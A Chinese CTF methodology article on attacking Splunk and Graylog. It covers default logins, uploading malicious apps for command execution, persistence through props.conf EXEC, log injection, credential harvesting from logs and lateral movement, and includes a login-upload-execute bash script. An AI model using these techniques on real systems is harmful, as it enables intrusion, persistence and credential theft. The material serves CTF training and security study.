---
title: "CTF Web - SIEM 平台：Splunk 与 Graylog 的接口面与凭据链"
categories: ["web"]
topics:
  - "Splunk REST API 与 8089 管理端口"
  - "Splunk 应用安装与脚本落地"
  - "Graylog 的 API token 与输入插件"
  - "日志平台的凭据聚合价值"
signals:
  - "端口 8000/8089 返回 Splunk 登录页或 server/info 响应"
  - "端口 9000 返回 Graylog 页面或 /api/system 可读"
  - "响应出现 SplunkD 或 Graylog Server 版本头"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - SIEM 平台：Splunk 与 Graylog 的接口面与凭据链

> **适用版本**：Splunk Enterprise 7.x–9.3、Universal Forwarder 7.x–9.x、Graylog 4.3–6.1
> **最后更新**：2026-12-10
> **覆盖**：Splunk 端口拓扑与 REST 面、登录与会话键语义、应用上传与自定义搜索命令、SPL 作业与 props/transforms 触发、Graylog 会话与输入面、日志凭据聚合与横向
> **参考**：Splunk REST API Reference、Splunk Admin Manual、Splunk App Packaging Spec、Graylog REST API、Graylog 安全配置说明、GELF Payload Spec

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先判读三件事：目标是一套还是两套界面、认证是否已开启、手上是否已有可用凭据。

Splunk 的 `8000` 与 `8089` 经常只开一个，Graylog 则 Web 与 REST 同端口，指纹差异比同版本号更有判别力。

出现 `splunkweb_csrf_token_8000` 说明流量走浏览器侧，只认 `Authorization` 头的 8089 才是 REST 快车道。

- 看到 `8000` 页面标题含 "Splunk"、静态资源走 `/en-US/static/@<build>/`，说明是 splunkweb，下一步查 `/en-US/account/login` 与 `splunkweb_csrf_token_8000` cookie 的语义。
- 看到 `8089` 直接返回 XML/JSON 且 `/services/server/info` 可读，说明 management port 暴露，下一步用 `admin:changeme` 打 `/services/auth/login`。
- 看到响应头 `Server: Splunkd` 或 body 出现 `Splunk 9.x.x`，说明版本已知，下一步对照该版本 REST 行为（尤其 free 许可下的匿名读）差异。
- 看到 `9000` 返回 Graylog 登录页，说明是 Graylog，下一步确认 `/api/system` 是否匿名可读，以及是否暴露 `X-Requested-By` 必需性。
- 看到 `/api/system` 返回 JSON 但页面要求登录，说明 REST 未做统一鉴权，下一步枚举可匿名读的 `/api/*` 端点找版本与 token 线索。
- 看到 `X-Requested-By header missing` 报错，说明已经摸到可写 API 面，下一步补齐该头按原请求重放。
- 看到 `9997` 或 `5044` 开放但 Web 无凭据，说明是数据入口而非管理入口，下一步尝试向其中注入伪造事件或从 `outputs.conf` 反推索引器。
- 看到同一主机同时出现 `8000`/`8089`/`9000`，说明日志平台被整体搬上了靶机，下一步优先打 8089 的 REST 面，再拿日志里的凭据打 9000。

## 核心知识点

### 1. Splunk 的端口拓扑与 `/services/` REST 面

Splunk Enterprise 默认开三组端口：`8000` 是 splunkweb 浏览器界面，`8089` 是 splunkd 的 management port（承载全部 REST 端点），`9997` 收 forwarder 数据，`8088` 是 HTTP Event Collector。

两者的信任边界不同：`8000` 走 cookie 与 CSRF 双重校验，`8089` 直接吃 `Authorization: Splunk <sessionKey>`，所以 CTF 里优先打 8089，只有 8000 时再补 CSRF 头。

`8089` 的 `/services/` 同时服务 UI 与 API，`/en-US/` 路径由 splunkweb 提供；两条路径挂的鉴权中间件不同，跨路径重放常出现"认证通过但 403"，不代表会话键无效。

REST 面以 `/services/` 为根，四组端点覆盖大部分利用路径：

- `/services/auth/login`：`POST username=...&password=...`，成功时 XML 返回 `<sessionKey>`，等价于拿到一个管理会话。
- `/services/apps/local`：GET 列已安装应用，POST 上传应用包（tar.gz），DELETE 卸载，写权限即代码落地入口。
- `/services/search/jobs`：`POST search=<SPL>&exec_mode=blocking` 创建作业，`/results` 取回结果，读权限即全量日志读取权限。
- `/services/server/info`：版本、license、build 号，多数版本允许低权限甚至匿名读取，是首选指纹端点。

默认凭据是 `admin:changeme`；首次登录后写入 `$SPLUNK_HOME/etc/passwd`，条目形如 `admin:$6$<salt>$<hash>`（旧版本为 `$1$`、`$7$`），读到文件即可离线爆破。

`license` 类型决定攻击面：`Free` 关闭多用户认证与调度搜索，常表现为匿名可读 `/services/`；`Enterprise` 试用版保留全部功能但到期后只读。

指纹判定看三处：响应头 `Server: Splunkd`、`/services/server/info` 的 `<version>` 节点、登录页静态资源路径 `/en-US/static/@<build>/`。

枚举顺序建议为：`server/info` 定版本 → `apps/local` 定应用面 → `search/jobs` 定数据面 → 再决定走应用上传还是只读检索。

### 2. 登录流程、会话键与 CSRF 语义

两条认证路径必须区分：`POST /services/auth/login` 走表单，返回 `<sessionKey>`；`GET /services/authentication/current-context` 则校验既有凭据是否仍有效。

拿到键之后的三种带法都有效：`Authorization: Splunk <sessionKey>`、cookie `splunkd_8089=<sessionKey>`、以及旧版本支持的 `Authorization: Basic base64(user:pass)`。

新版同时接受 `Authorization: Bearer <token>` 用于 HEC 与部分 token 场景，但它与 `Splunk` 前缀并不通用，混用会得到 401 而不是 403。

走 splunkweb（8000）时，任何 POST 都需要 `X-Splunk-Form-Key` 头，其值等于 cookie `splunkweb_csrf_token_8000`；缺头返回 403 且 body 含 "Form key not found"。

因此从浏览器 cookie 直接重放请求时，必须同时提取 CSRF cookie 并复制到请求头，否则认证成功而写入失败，这是最容易误判为"权限不足"的坑。

会话键默认 30 分钟空闲过期，批量操作前先 `GET /services/authentication/current-context` 探活，失效时返回 401 与 `Session is expired` 提示。

`/en-US/account/login` 页面无 JS 时会回落到带 `return_to` 的表单，检查 `return_to` 是否接受外部域即可判断是否存在开放重定向。

启用 SSO 的实例在 `authentication.conf` 里写 `[authentication] authType=SAML|ProxySSO`；`ProxySSO` 信任前置代理注入的 `REMOTE_USER` 头，代理未剥离客户端同名头时可直接伪造身份。

`free` 许可关闭多用户认证，很多实例因此以匿名身份即可读 `/services/`，枚举前先看 `/services/licenser/groups` 返回的 license 组名。

口令重置接口 `POST /services/authentication/users/<name>` 在持有 admin 会话键时可跳过 `oldpassword`，常用于持久化；`/services/authentication/httpauth-tokens` 则用于列出并吊销活动会话。

修改既有用户时 `name` 与 `password` 是必填字段，`password` 传明文、成功后不回显，返回 200 与 `<entry>`；漏传 `name` 会得到 400 且不消耗会话键。

### 3. 应用上传、静态目录与自定义搜索命令

Splunk 应用是 `$SPLUNK_HOME/etc/apps/<app>` 下的目录，打包为 tar.gz 后根目录须含 `default/app.conf`，否则线上解包会失败并返回 400。

上传端点 `POST /services/apps/local`，multipart 表单字段为 `name=@app.tgz` 与 `filename=true`；返回 201 后应用立即解包并装入 apps 目录，无需重启即可被 SPL 引用。

`app.conf` 的 `[install] state = enabled` 决定应用是否加载；上传后若列表里 `disabled` 为 true，用 `POST /services/apps/local/<app>/enable` 打开再试命令。

安装后的目录里有三个位置最有价值：

- `appserver/static/`：经 `/en-US/static/app/<app>/<file>` 直接可取，旧版本对静态资源不做鉴权，适合投递二阶段脚本与素材。
- `bin/`：脚本目录，配合 `commands.conf` 的 `[mycmd]` + `filename = mycmd.py` 注册为 SPL 命令，`| mycmd` 即以 splunkd 运行用户身份执行。
- `default/inputs.conf`：可注册 `[script://./bin/x.sh]` 脚本化输入，按 `interval` 周期执行，等价于定时任务，持久性最好。

`commands.conf` 里 `chunked = true` 决定是否流式传参，`passauth = true` 会把会话键作为参数传给脚本，脚本内可回调 REST 完成自举。

`appserver/static/` 下的 `.py` 不会被解释器执行，只有被 `bin/` 或 `commands.conf` 引用的脚本才会跑，把 webshell 丢静态目录通常只能拿到源码回显。

应用安装要求 `admin` 或具备 `install_apps` 能力的角色；free 许可下该端点常直接开放，因此"能读 apps 列表"不等于"不能上传"。

排查时先列 `/services/apps/local?output_mode=json` 找 `updated` 时间戳异常、`author` 为空、`version` 手工填写的第三方应用，这些往往是前一轮攻击留下的后门。

卸载用 `DELETE /services/apps/local/<name>`；若上传返回 400，优先检查包内是否缺 `default/app.conf` 与 `metadata/default.meta`。

### 4. SPL 作业里的执行原语

`/services/search/jobs` 接收的 SPL 支持多条内建命令，其中三条直接触达系统执行：

- `| script <path> [args]`：调用 `bin/` 下脚本，参数经 `sys.argv` 传入，输出须是合法结果集，否则作业报 "External search command exited with code"。
- `| run <savedsearch>`：以已保存搜索的上下文执行，可放大既有高权限作业的效果，也能读到其权限范围内的索引。
- `| sendalert <action>` 与 `| collect`：前者在配置了告警动作时调用外部脚本，后者写索引，属间接执行与落盘。

索引期还有两条更隐蔽的路径，写文件即可触发，不需要再碰 REST：

- `props.conf` 的 `EXEC = /path/script`：事件匹配 `[<sourcetype>]` 时由 splunkd 执行脚本，事件走 stdin、stdout 成为 `EXEC` 字段。
- `transforms.conf` 的 `external_cmd = lookup.py`（配合 `external_type = python`）：外部查找在搜索时调用脚本，常被伪装成字段富化。

两者的前提都是目标 app 的 `default/` 可写；通过应用上传落地后，这条链不再依赖会话键存活，属于持久化路线。

`props.conf` 的 `EXEC` 属索引期执行，改完要等新事件入库才触发；只想立刻验证时用 `| script` 更快，别拿 EXEC 当即时回显。

`| script` 与 `| eval` 里的表达式要分清：后者只在搜索进程内计算，不产生进程，误把它当执行原语会白等半天响应。

作业执行用 `exec_mode=oneshot` 直接取回结果，长作业则 `exec_mode=blocking` 后轮询 `/services/search/jobs/<sid>/results?output_mode=json`。

`dispatch.earliest_time`/`latest_time` 控制时间窗，取全量日志写 `0` 到 `now`；`search index=_internal` 是权限最低也最容易出凭据的入口。

### 5. Graylog 的会话、版本与输入面

Graylog 默认 `9000` 同端口提供 Web 与 REST，`/api/` 前缀即 REST；`/api/system` 常可匿名读到版本、节点 ID、时区与消息吞吐。

登录 `POST /api/system/sessions`，JSON 体 `{"username":...,"password":...}`，必须带 `X-Requested-By`（值任意，用于阻断 CSRF），成功返回 `session_id` 并下发 `JSESSIONID`。

响应体里的 `valid_until` 给出会话绝对过期时间，比 cookie 的 `Max-Age` 更可靠，复现脚本用它判断是否需要重新登录。

Graylog 4.x 起收紧了一部分 `/api/system/*` 的匿名访问，5.x 又把 `X-Requested-By` 变成强校验；同一份 payload 在不同版本上表现不同，先定版本再写利用。

所有写操作（POST/PUT/DELETE）都要求 `X-Requested-By`，缺失时返回 400 且提示 "X-Requested-By header missing"，这是复现脚本最常卡住的一步。

API token 的用法与口令不同：`Authorization: Basic base64(<token>:token)`，即用户名是 token 本身、口令字面量为 `token`；泄漏一个 token 等价于拿到对应用户全部权限。

输入面在 `/api/inputs`：GET 列现有 input（类型、绑定地址、端口），POST 可新建；`GELF UDP/TCP` 默认 `12201`，`Beats` 常用 `5044`，`HTTP GELF` 走 `12201/tcp`。

新建 GELF 输入要提供 `{"title":...,"type":"org.graylog2.inputs.gelf.udp.GELFUDPInput","configuration":{"bind_address":"0.0.0.0","port":12201}}` 这类结构，字段名写错返回 400 并指明缺失项。

GELF 消息里 `_` 前缀的自定义字段不经过滤即入库，向 `_http_headers`、`_user` 之类字段塞内容可污染后续检索与面板渲染，也是日志注入的落点。

`/api/system/cluster` 返回节点角色与版本，`/api/system/processing/status` 返回索引吞吐；两者常作为未授权信息泄露的探测点。

`/api/search/universal/relative` 的 `query` 支持 Lucene 语法，`*` 配 `range` 秒数即可全量翻日志，是替代 Splunk 检索的最低成本入口。

默认口令是 `admin:admin`，初始化后未改的实例在 CTF 中很常见；`/api/users` 在旧版本对只读 token 也会返回用户名列表。

### 6. 日志平台的凭据聚合面

SIEM 的价值不在单机，而在它汇集了什么。拿到读权限后按四类目标检索：

- 明文口令：脚本化输入的 `inputs.conf`、应用配置里的 `password =` 字段、`savedsearches.conf` 中内联的凭据。
- 转发器配置：Universal Forwarder 的 `outputs.conf` 记录 `[tcpout:<name>]` 的 `server = host:9997` 与 `sslCertPath`，据此可画出索引器拓扑。
- 资产与账号：`index=_internal` 与 `index=_audit` 里有登录失败、`sourcetype=splunkd` 的 REST 调用记录，反查可得内网主机名与账号名。
- 搜索历史：`/services/search/jobs` 的历史作业常含管理员调试时粘贴的口令或 token，直接 `GET .../results` 即可读回。

`$SPLUNK_HOME/etc/system/local/` 下的 `inputs.conf` 与 `outputs.conf` 优先级高于应用包里的 default 副本，读配置时两处都要看，否则会漏掉真正生效的转发目标。

Graylog 侧对应的是 `/api/search/universal/*` 与 `/api/streams`，流规则里可能写死 webhook URL 与共享密钥，`/api/sidecars` 则暴露采集器清单。

`server.conf` 里常写着 `mongodb://` 连接串与 `elasticsearch_hosts`，一旦泄漏即意味着可以绕过应用层直连存储读原始日志。

检索关键词应覆盖 `password`、`passwd`、`token`、`secret`、`Authorization`、`BEGIN RSA PRIVATE KEY`、`mongodb://`、`mysql://`。

凭据按前缀分类比全文搜 `token` 更准：`AKIA`/`ASIA` 是云厂商 AccessKey，`ghp_`/`glpat-` 是代码平台 token，`xoxb-` 是协作工具 bot 令牌。

把读到的账号按 `host:port` 归组，优先试 SSH（22）、WinRM（5985/5986）、数据库（3306/1433/5432）与 SMB（445），完成从日志平台到内网主机的横向。

注意 SIEM 里的凭据多为服务账号，若目标域名与日志中 `user@domain` 后缀一致，用同一口令先打一遍域内资产命中率最高。

## 攻击链与解题流程

下列命令采用紧凑写法：`<target>:8089` 之前省略协议前缀，TLS 端口自行补全，`-k` 表示跳过自签证书校验。

### Step 1：端口与指纹清点

**目的**：确认目标是 Splunk 还是 Graylog，哪个端口对外，版本落在哪一段。
**命令**：`nmap -sV -p 8000,8089,9997,8088,9000,12201,5044 <target>`，再 `curl -sk <target>:8089/services/server/info`
**失败分支**：全端口 filtered 时改 `-Pn` 加 `--source-port 53`；8089 只回 TLS 错误说明是自签证书，加 `-k`；仅 8000 可通则改走 web 路径并准备 CSRF 头。

### Step 2：认证面试探

**目的**：拿到会话键，或确认匿名可读。
**命令**：
    curl -sk -d "username=admin&password=changeme" <target>:8089/services/auth/login
**失败分支**：401 且 body 含 "Login failed" 说明口令错，转默认口令表与其他端口；返回 "Form key not found" 说明请求走了 8000 代理，补 `X-Splunk-Form-Key`；free 许可直接跳过登录读 `/services/apps/local`。

### Step 3：权限面枚举

**目的**：找出可写端点与已装应用，判断走落地还是只读。
**命令**：`curl -sk -H "Authorization: Splunk <key>" "<target>:8089/services/apps/local?output_mode=json"`
**失败分支**：403 说明角色不足，改试 `/services/search/jobs` 的只读作业；返回空列表说明无第三方应用，改走 `inputs.conf` 脚本化输入或 `props.conf` 路径；`output_mode` 不被支持时去掉该参数读 XML。

### Step 4：落地与执行

**目的**：把命令执行落到 splunkd 运行用户上下文，并拿到回显。
**命令**：`curl -sk -H "Authorization: Splunk <key>" -F "name=@evil.tgz" -F "filename=true" <target>:8089/services/apps/local`，随后以 SPL `| mycmd whoami` 提交作业。
**失败分支**：上传 400 说明包结构不合规（缺 `default/app.conf`）；`| mycmd` 报 "Unknown search command" 说明 `commands.conf` 未生效，检查 app 的 `state` 与是否需要重启；写操作全被拒则转 Graylog 的 `GELF` 输入做日志注入。

### Step 5：凭据聚合与横向

**目的**：从日志里捞出下一跳凭据与内网拓扑。
**命令**：`curl -sk -H "Authorization: Splunk <key>" --data-urlencode 'search=search index=* password OR token' "<target>:8089/services/search/jobs?exec_mode=oneshot&output_mode=json"`
**失败分支**：作业超时改 `exec_mode=blocking` 再轮询 `results`；无结果改查 `_internal`/`_audit` 或放宽 `earliest=0`；Graylog 侧改 `/api/search/universal/relative?query=password&range=86400`。

## 常见变体与绕过

- **默认口令直登**：`admin:changeme`（Splunk）与 `admin:admin`（Graylog）未改，判据是 `/services/auth/login` 或 `/api/system/sessions` 直接返回会话键/会话体。
- **free 许可匿名读**：license 为 `Free` 时关闭多用户认证，判据是未带任何凭据访问 `/services/apps/local` 返回 200 与 JSON 列表。
- **CSRF 头缺失被误判**：服务端已认证但拒绝写入，判据是 403 且 body 含 "Form key not found" 或 "X-Requested-By header missing"，补头即通。
- **ProxySSO 信任头伪造**：前置代理未剥离客户端自带头，判据是带 `REMOTE_USER: admin` 直接返回 200 的 `/services/authentication/current-context`。
- **应用包上传 RCE**：`/services/apps/local` 接受 tar.gz，判据是上传返回 201 且列表出现新条目，再用 `| mycmd id` 验证执行。
- **props.conf EXEC 持久化**：改 `default/props.conf` 增加 `EXEC`，判据是新事件入库后出现对应 `EXEC` 字段或反向连接。
- **Graylog token 泄漏**：配置、前端源码或日志里出现 token，判据是 `curl -u <token>:token /api/system` 返回 200 与版本信息。
- **GELF 字段注入**：向 `12201` 发带 `_` 前缀字段的消息，判据是 `/api/search/universal/*` 能检索到注入内容且未被转义。

## 工具与脚本模板

- `nmap -sV -p 8000,8089,9000,9997,12201`：先定端口语义，`-sV` 能直接标出 Splunkd 与 Graylog 版本。
- `curl -sk <target>:8089/services/server/info`：读版本与 license，`-k` 跳过自签证书，`<version>` 节点即答案。
- `curl -sk -d "username=admin&password=changeme" .../services/auth/login`：拿 `<sessionKey>`，`-o -` 直接看 XML 响应。
- `splunk-sdk`（Python）：`client.login()` 后调 `client.apps.create()` 上传应用，比手写 multipart 稳。
- `curl -F "name=@app.tgz" -F "filename=true" .../services/apps/local`：应用落地，`filename=true` 不能省。
- `curl -u <token>:token -H "X-Requested-By: x" .../api/system/sessions`：Graylog 侧认证与写操作的标准组合。
- `curl .../api/inputs?output_mode=json` 与 `.../api/system/cluster`：一次拿输入面与节点拓扑。
- `gelf`（Python 库）或 `nc -u <target> 12201`：向 GELF UDP 输入投递伪造事件，验证未授权写入。
- `jq`：把 `output_mode=json` 的作业结果拍平，`jq '.results[] | ._raw'` 适合快速筛凭据。
- `tcpdump -ni any port 9997 or port 12201`：抓明文转发流量，判断是否存在未加密的 forwarder 通道。
- `feroxbuster -u <target>:8000 -w <wordlist>`：对 splunkweb 做目录枚举，重点找残留的 app 静态路径。

```bash
# 最小链路：登录 -> 上传应用 -> 触发命令（B 为 host:port，协议前缀按 TLS 补全）
B=$T:8089
KEY=$(curl -sk -d 'username=admin&password=changeme' "$B/services/auth/login" | grep -oP '(?<=<sessionKey>)[^<]+')
curl -sk -H "Authorization: Splunk $KEY" -F "name=@evil.tgz" -F "filename=true" "$B/services/apps/local"
curl -sk -H "Authorization: Splunk $KEY" --data-urlencode 'search=| mycmd id' --data 'exec_mode=oneshot&output_mode=json' "$B/services/search/jobs"
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 登录成功但写操作 403 | 走的是 8000，缺 `X-Splunk-Form-Key` | 从 `splunkweb_csrf_token_8000` cookie 取值补头 |
| 上传应用返回 400 | tar.gz 内缺 `default/app.conf` | 本地按规范打包后在 8089 直连重试 |
| 自定义搜索命令报 Unknown search command | `commands.conf` 未生效或 app 未启用 | 检查 `state`，重启 splunkd 后重试 |
| Graylog 全部写操作 400 | 缺 `X-Requested-By` | 任意非空值补上，header 名大小写不敏感 |
| token 认证 401 | 把 token 当密码单用 | 必须 `<token>:token` 做 Basic 编码 |
| 作业一次拿不到结果 | `exec_mode=oneshot` 对长搜索超时 | 改 `blocking` 或异步 `sid` 轮询 `results` |

- 验证：`/services/server/info` 的 `<version>` 要与响应头 `Server` 一致，避免被反代改写版本。
- 验证：上传后用 `GET /services/apps/local?output_mode=json` 确认新条目存在且 `disabled` 为 false。
- 验证：命令执行证据必须落在响应里（`mycmd id` 的 stdout 出现在 `results`），不要只凭 201 判断成功。
- 验证：Graylog 侧先 `GET /api/system` 拿版本，再用 token 复测同一端点，200 与 401 的差异即 token 有效性。
- 验证：横向前用 `index=_audit` 里最近的登录记录确认账号仍有效，避免拿过期服务账号空转。

## 进阶方向

- 研究 Splunk 的 `deployment server`（`/services/deployment/server`）如何向 agent 下发应用包，这条链可绕过单机的上传限制。
- 深挖 `passauth = true` 的自定义命令把会话键传给脚本后的自举路径，评估无 admin 权限时的提权可能。
- 分析 `splunkd` 以 root 运行的常见部署与 `bin/` 脚本的权限继承，确认命令执行的实际用户与容器逃逸面。
- 追踪 Graylog 的 sidecar 采集器注册流程（`/api/sidecars`），评估伪造采集器下发配置的可行性。
- 对比 Splunk HEC（8088）与 Graylog GELF 的鉴权差异，研究仅暴露数据入口时能否构造可被检索的伪造事件。
- 研究 SAML 与 ProxySSO 配置下的断言签名校验缺失，尤其是属性到角色映射是否可控。
- 评估日志平台存储后端（Splunk 的 bucket、Graylog 的 OpenSearch）是否独立暴露，从存储层直读原始日志绕过应用鉴权。
- 梳理多租户部署下的索引权限边界（`srchIndexesAllowed`），确认低权角色能否通过 `| map` 或子搜索越权读取。

## 参考来源

- Splunk Enterprise REST API Reference（`/services/auth/login`、`/services/apps/local`、`/services/search/jobs` 的请求与响应语义）
- Splunk Admin Manual（`props.conf` 的 `EXEC`、`transforms.conf` 的 `external_cmd`、`commands.conf` 的 `passauth`）
- Splunk App Packaging Spec（应用包目录结构与 `default/app.conf` 的必需字段）
- Graylog REST API 文档（`/api/system/sessions`、`/api/inputs`、`X-Requested-By` 与 token 的 Basic 认证约定）
- Graylog 安全配置说明（会话、CSRF 防护与 API token 的权限继承）
- GELF Payload Specification（`_` 前缀自定义字段与 UDP/TCP 传输格式）
